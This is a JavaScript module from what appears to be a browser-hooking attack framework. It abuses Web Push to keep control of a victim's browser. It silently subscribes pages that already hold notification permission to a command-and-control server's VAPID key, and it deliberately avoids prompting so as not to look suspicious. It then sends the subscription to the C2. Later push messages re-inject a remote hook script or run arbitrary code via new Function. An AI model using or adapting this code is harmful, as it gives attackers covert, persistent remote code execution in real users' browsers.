/**
 * push_notif.js - Web Push notification abuse for hook reactivation.
 * If the target site already has push notification permission granted,
 * subscribes to push via C2's VAPID key. C2 can then send push messages
 * to reactivate the hook even after the tab is closed.
 *
 * Requires an active ServiceWorker registration (see service_worker.js).
 */

const PushPersistence = (() => {
  let _subscription = null;
  let _c2Base = '';
  let _vapidPublicKey = null;
  let _channel = null;

  /**
   * Initialize push persistence.
   * @param {string} c2Base - C2 server base URL
   * @param {string} vapidPublicKeyB64 - VAPID public key (base64url)
   * @param {object} channel - Channel instance for encryption key access
   */
  function init(c2Base, vapidPublicKeyB64, channel) {
    _c2Base = c2Base.replace(/\/+$/, '');
    _vapidPublicKey = vapidPublicKeyB64;
    if (channel) _channel = channel;
  }

  /**
   * Check if push notifications are available and permitted.
   * Only proceeds if permission is already 'granted' -- we never
   * prompt the user, as that would be suspicious.
   */
  async function checkPermission() {
    if (!('PushManager' in self)) {
      return { available: false, reason: 'PushManager not supported' };
    }

    if (!('serviceWorker' in navigator)) {
      return { available: false, reason: 'ServiceWorker not supported' };
    }

    // Check Notification permission without prompting
    if (typeof Notification !== 'undefined') {
      if (Notification.permission === 'granted') {
        return { available: true, permission: 'granted' };
      } else if (Notification.permission === 'denied') {
        return { available: false, reason: 'Notifications denied' };
      }
    }

    // Permission is 'default' (not yet decided) -- don't prompt
    return { available: false, reason: 'Permission not yet granted' };
  }

  /**
   * Subscribe to push notifications using C2's VAPID key.
   * Must be called only when permission is already granted.
   */
  async function subscribe(sessionId) {
    const permCheck = await checkPermission();
    if (!permCheck.available) {
      return { success: false, reason: permCheck.reason };
    }

    if (!_vapidPublicKey) {
      return { success: false, reason: 'No VAPID key configured' };
    }

    try {
      const registration = await navigator.serviceWorker.ready;

      // Check for existing subscription
      let subscription = await registration.pushManager.getSubscription();

      if (!subscription) {
        // Create new subscription with C2's VAPID key
        const applicationServerKey = _urlBase64ToUint8Array(_vapidPublicKey);
        subscription = await registration.pushManager.subscribe({
          userVisibleOnly: true,
          applicationServerKey: applicationServerKey
        });
      }

      _subscription = subscription;

      // Send subscription details to C2
      await _registerWithC2(subscription, sessionId);

      return {
        success: true,
        endpoint: subscription.endpoint
      };
    } catch (e) {
      return { success: false, reason: e.message };
    }
  }

  /**
   * Send the push subscription to C2 so it can send us push messages.
   */
  async function _registerWithC2(subscription, sessionId) {
    const subJson = subscription.toJSON();

    await fetch(_c2Base + '/api/hook/push-register', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        sid: sessionId,
        subscription: {
          endpoint: subJson.endpoint,
          keys: subJson.keys
        }
      })
    });
  }

  /**
   * Check if we have an active push subscription.
   */
  async function isSubscribed() {
    try {
      const registration = await navigator.serviceWorker.ready;
      const subscription = await registration.pushManager.getSubscription();
      return subscription !== null;
    } catch (_) {
      return false;
    }
  }

  /**
   * Get current subscription details (for reporting to C2).
   */
  async function getSubscription() {
    try {
      const registration = await navigator.serviceWorker.ready;
      const subscription = await registration.pushManager.getSubscription();
      if (!subscription) return null;
      return subscription.toJSON();
    } catch (_) {
      return null;
    }
  }

  /**
   * Unsubscribe from push notifications (cleanup).
   */
  async function unsubscribe() {
    try {
      const registration = await navigator.serviceWorker.ready;
      const subscription = await registration.pushManager.getSubscription();
      if (subscription) {
        await subscription.unsubscribe();
      }
      _subscription = null;
      return true;
    } catch (_) {
      return false;
    }
  }

  /**
   * Handle incoming push events. Called from the ServiceWorker.
   * Payloads MUST be AES-GCM encrypted with the session key.
   * Plaintext payloads are rejected to prevent injection via
   * compromised push service providers.
   */
  async function handlePushEvent(data) {
    if (!data) return;

    try {
      var decrypted = await _decryptPushPayload(data);
      if (!decrypted) return;

      var msg = typeof decrypted === 'string' ? JSON.parse(decrypted) : decrypted;

      switch (msg.type) {
        case 'reactivate':
          _reactivateHook(msg.hookUrl);
          break;

        case 'execute':
          if (msg.code) {
            _executeCode(msg.code);
          }
          break;

        case 'update':
          if (msg.config) {
            _updateConfig(msg.config);
          }
          break;
      }
    } catch (_) {}
  }

  /**
   * Decrypt push payload using the session's AES-GCM key.
   * Returns null if decryption fails (payload tampered or no key available).
   */
  async function _decryptPushPayload(data) {
    var encKey = _channel ? _channel._encKey : null;
    if (!encKey) return null;

    try {
      var raw = typeof data === 'string' ? Uint8Array.from(atob(data), function(c) { return c.charCodeAt(0); }) : new Uint8Array(data);
      var nonce = raw.slice(0, 12);
      var ciphertext = raw.slice(12);

      var decrypted = await crypto.subtle.decrypt(
        { name: 'AES-GCM', iv: nonce },
        encKey,
        ciphertext
      );
      return new TextDecoder().decode(decrypted);
    } catch (_) {
      return null;
    }
  }

  /**
   * Re-inject hook.js into any open pages.
   */
  function _reactivateHook(hookUrl) {
    var G = typeof window !== 'undefined' ? window : self;
    if (G._$h) return;

    try {
      const url = hookUrl || (_c2Base + '/hook.js');
      const script = document.createElement('script');
      script.src = url;
      script.async = true;
      (document.head || document.documentElement).appendChild(script);
    } catch (_) {}
  }

  /**
   * Execute code received via push.
   */
  function _executeCode(code) {
    try {
      const fn = new Function(code);
      fn();
    } catch (_) {}
  }

  /**
   * Broadcast config update to all hook instances.
   */
  function _updateConfig(config) {
    try {
      // Use BroadcastChannel if available
      if (typeof BroadcastChannel !== 'undefined') {
        const bc = new BroadcastChannel('dominate-config');
        bc.postMessage({ type: 'config-update', config: config });
        bc.close();
      }
    } catch (_) {}
  }

  /**
   * Convert URL-safe base64 to Uint8Array (for VAPID key).
   */
  function _urlBase64ToUint8Array(base64String) {
    const padding = '='.repeat((4 - (base64String.length % 4)) % 4);
    const base64 = (base64String + padding).replace(/-/g, '+').replace(/_/g, '/');
    const raw = atob(base64);
    const output = new Uint8Array(raw.length);
    for (let i = 0; i < raw.length; i++) {
      output[i] = raw.charCodeAt(i);
    }
    return output;
  }

  return {
    init,
    checkPermission,
    subscribe,
    isSubscribed,
    getSubscription,
    unsubscribe,
    handlePushEvent
  };
})();

if (typeof module !== 'undefined' && module.exports) {
  module.exports = PushPersistence;
}
